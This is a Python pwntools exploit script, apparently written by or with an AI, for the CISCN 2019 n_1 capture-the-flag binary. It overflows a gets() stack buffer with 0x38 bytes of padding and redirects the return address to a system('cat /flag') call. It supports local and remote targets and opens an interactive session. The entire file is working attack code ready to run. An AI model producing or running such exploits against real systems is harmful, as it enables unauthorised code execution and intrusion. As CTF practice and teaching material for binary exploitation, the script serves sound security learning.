#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
================================================================================
CISCN 2019 n_1 - Stack Buffer Overflow Exploit (AI-Enhanced Version)
================================================================================

Target Binary: ciscn_2019_n_1 (64-bit ELF, x86-64)
Vulnerability Type: Stack Buffer Overflow
Architecture: x86-64 (64-bit Linux)

Binary Protections:
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)

Vulnerability Analysis:
    The func() function uses gets() to read user input into a 0x30-byte stack
    buffer without any bounds checking. This allows an attacker to overflow
    the buffer and overwrite the return address.

    The binary conveniently contains a call to system("cat /flag") at address
    0x4007cc, which we can redirect execution to.

Exploitation Strategy:
    1. Send 0x38 bytes of padding (0x30 buffer + 8 bytes saved rbp)
    2. Overwrite return address with 0x4007cc (system("cat /flag"))
    3. When func() returns, it jumps to system("cat /flag")

Memory Layout:
    [buffer 0x30 bytes] [saved rbp 8 bytes] [return address]

Author: AI Security Analysis
Date: 2026-05-10
================================================================================
"""

from pwn import *
import argparse

# Context setup for 64-bit x86
context.arch = 'amd64'
context.os = 'linux'
context.log_level = 'info'

# Configuration
BINARY_PATH = './ciscn_2019_n_1'


class CISCN2019N1Exploit:
    """Exploit class for CISCN 2019 n_1 stack overflow vulnerability"""

    def __init__(self, target=None, port=None, debug=False):
        """
        Initialize exploit

        Args:
            target: Remote host IP (None for local)
            port: Remote port (None for local)
            debug: Enable GDB debugging
        """
        self.target = target
        self.port = port
        self.debug = debug
        self.io = None

    def connect(self):
        """Establish connection to target"""
        if self.target and self.port:
            self.io = remote(self.target, self.port)
            log.info(f"Connected to {self.target}:{self.port}")
        else:
            self.io = process(BINARY_PATH)
            log.info("Started local process")

            if self.debug:
                gdb.attach(self.io, '''
                    b *0x4006c8
                    c
                ''')

    def exploit(self):
        """
        Execute the stack overflow exploit

        The func() function has a stack buffer of 0x30 bytes.
        gets() reads unlimited input, allowing us to overflow.

        Stack layout:
        - buffer: 0x30 bytes
        - saved rbp: 8 bytes
        - return address: 8 bytes

        Total padding needed: 0x30 + 8 = 0x38 bytes
        """
        log.info("=" * 60)
        log.info("Starting Stack Buffer Overflow Exploit")
        log.info("=" * 60)

        # Target address: system("cat /flag")
        # This is a direct call within the binary
        system_cat_flag = 0x4007cc
        log.info(f"Target address: system('cat /flag') @ {hex(system_cat_flag)}")

        # Construct payload
        # 0x38 bytes padding + return address
        padding = b'A' * 0x38
        payload = padding + p64(system_cat_flag)

        log.info(f"Payload size: {len(payload)} bytes")
        log.info(f"Offset to return address: 0x38 (56 bytes)")

        # Send payload
        log.info("Sending payload...")
        self.io.sendline(payload)

        # Receive output
        log.success("Exploit sent! Waiting for output...")
        try:
            output = self.io.recvall(timeout=5)
            log.success(f"Output:\n{output.decode(errors='ignore')}")
        except:
            pass

        return self.io

    def interactive(self):
        """Enter interactive mode"""
        self.io.interactive()


def main():
    """Main entry point"""
    parser = argparse.ArgumentParser(
        description='CISCN 2019 n_1 Stack Overflow Exploit',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
    Local exploitation:
        python3 exp.py

    Remote exploitation:
        python3 exp.py -t 192.168.1.1 -p 9999

    Debug mode:
        python3 exp.py -d
        """
    )
    parser.add_argument('-t', '--target', help='Remote target IP')
    parser.add_argument('-p', '--port', type=int, help='Remote target port')
    parser.add_argument('-d', '--debug', action='store_true',
                        help='Enable GDB debugging')

    args = parser.parse_args()

    # Create and run exploit
    exploit = CISCN2019N1Exploit(
        target=args.target,
        port=args.port,
        debug=args.debug
    )

    try:
        exploit.connect()
        exploit.exploit()
        exploit.interactive()

    except KeyboardInterrupt:
        log.info("Exploit interrupted by user")
    except Exception as e:
        log.error(f"Exploit failed: {e}")
        raise


if __name__ == "__main__":
    main()
